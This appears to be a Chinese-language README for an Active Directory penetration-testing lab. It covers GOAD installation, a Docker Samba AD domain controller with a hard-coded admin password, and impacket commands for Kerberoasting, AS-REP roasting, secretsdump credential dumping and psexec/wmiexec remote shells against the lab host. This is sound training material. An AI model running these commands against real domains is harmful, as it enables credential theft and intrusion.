# AD 靶場（GOAD 與輕量 Samba AD）

## 選項比較

| 方式 | 內容 | 需求 | 是否能在本 lab 直接跑 |
|------|------|------|----------------------|
| **GOAD**（Game of Active Directory） | 多台 Windows Server + Windows 10、完整網域、Kerberos、多條攻擊路徑 | Terraform + VirtualBox/Proxmox/Azure、40GB+ RAM、Windows ISO | ✗（需要虛擬化與 Windows，不是純 Docker） |
| **Samba AD DC**（本目錄 compose） | Linux 上的 AD 相容網域控制站（LDAP/Kerberos/SMB） | Docker | ✓（可列舉、kerberoast 練習有限） |

---

## 一、GOAD 完整安裝

GOAD 由 Mayfly/Orange Cyberdefense 維護：<https://github.com/Orange-Cyberdefense/GOAD>

### 需求

- Linux 或 macOS 主機，含 VirtualBox 或 Proxmox，或 Azure 訂閱
- 至少 8 vCore / 32–40 GB RAM / 100 GB 磁碟（依 lab 大小）
- Terraform 1.1+
- Windows Server 2019/2022 與 Windows 10/11 ISO（自行取得授權）

### 安裝步驟

```bash
git clone https://github.com/Orange-Cyberdefense/GOAD
cd GOAD

# 建議用 python venv
python3 -m venv .venv && source .venv/bin/activate
pip install ansible-core

# 互動式設定：選 provider（virtualbox / proxmox / azure）、lab 大小
./goad.sh -p virtualbox

# 部署
./goad.sh install -p virtualbox -l GOAD

# 或只起部分
./goad.sh install -p virtualbox -l GOAD -o dc01,dc02,srv02
```

常用指令：

```bash
./goad.sh status
./goad.sh stop
./goad.sh destroy
```

### 預設網域資訊（GOAD）

| 項目 | 值 |
|------|----|
| Domain | `sevenkingdoms.local` |
| NetBIOS | `SEVENKINGDOMS` |
| DC01 | `192.168.x.10`（King's Landing） |
| 使用者 | 見 GOAD 文件（如 `jon.snow` / 密碼） |

### 從 attacker 容器打 GOAD

把 attacker 接到能路由到 GOAD 網段的網路（GOAD 預設在 host-only 網段），或直接在主機運行 Kali。

---

## 二、輕量 Samba AD DC（可在此 lab 跑）

啟動：

```bash
docker compose -f docker-compose.yml -f network/ad/docker-compose.ad.yml up -d
```

網域資訊：

| 項目 | 值 |
|------|----|
| Realm | `LAB.LOCAL` |
| Domain (NetBIOS) | `LAB` |
| Administrator 密碼 | `Passw0rd!` |
| LDAP | `ldap://127.0.0.1:389` |
| SMB | `127.0.0.1:445` |

### 列舉（attacker 容器）

```bash
nmap -sV -p 88,389,445,636 samba-ad
# LDAP 匿名/憑證列舉
ldapsearch -x -H ldap://samba-ad -D "Administrator@LAB.LOCAL" -w 'Passw0rd!' -b "dc=lab,dc=local" "(objectClass=user)" sAMAccountName
# SMB 列舉
smbclient -L //samba-ad -U 'LAB\Administrator%Passw0rd!'
enum4linux -a samba-ad
```

### 用 impacket（attacker 容器，指令為 `impacket-` 前綴）

```bash
# Kerberoast（若 SPN 存在）
impacket-GetUserSPNs LAB.LOCAL/Administrator:'Passw0rd!' -dc-ip samba-ad -request
# AS-REP roast
impacket-GetNPUsers LAB.LOCAL/ -dc-ip samba-ad -usersfile users.txt -no-pass
# secretsdump（需管理員）
impacket-secretsdump LAB.LOCAL/Administrator:'Passw0rd!'@samba-ad
# 遠端執行
impacket-psexec LAB.LOCAL/Administrator:'Passw0rd!'@samba-ad
impacket-wmiexec LAB.LOCAL/Administrator:'Passw0rd!'@samba-ad
```

> Samba AD 不支援完整的 GPO / 部分 AD 功能，但足以練習 LDAP/SMB/Kerberos 列舉與憑證攻擊。要完整 AD 攻擊鏈請用 GOAD。

---

## 三、AD 常見攻擊流程

1. 列舉網域（`enum4linux`、`ldapsearch`、`bloodhound-python`）。
2. 找 AS-REP roastable 帳號（`GetNPUsers.py`）。
3. Kerberoast（`GetUserSPNs.py`）。
4. 密碼噴灑（`hydra`、`netexec smb ... -u users -p pass`）。
5. 取得憑證後 dump（`secretsdump.py`）。
6. 權限提升（ACL abuse、GPO、unconstrained delegation）。
7. 橫向移動（`psexec.py`、`wmiexec.py`、`evil-winrm`）。

指令速查見 [`tools/cheatsheets/powershell.md`](../../tools/cheatsheets/powershell.md)。
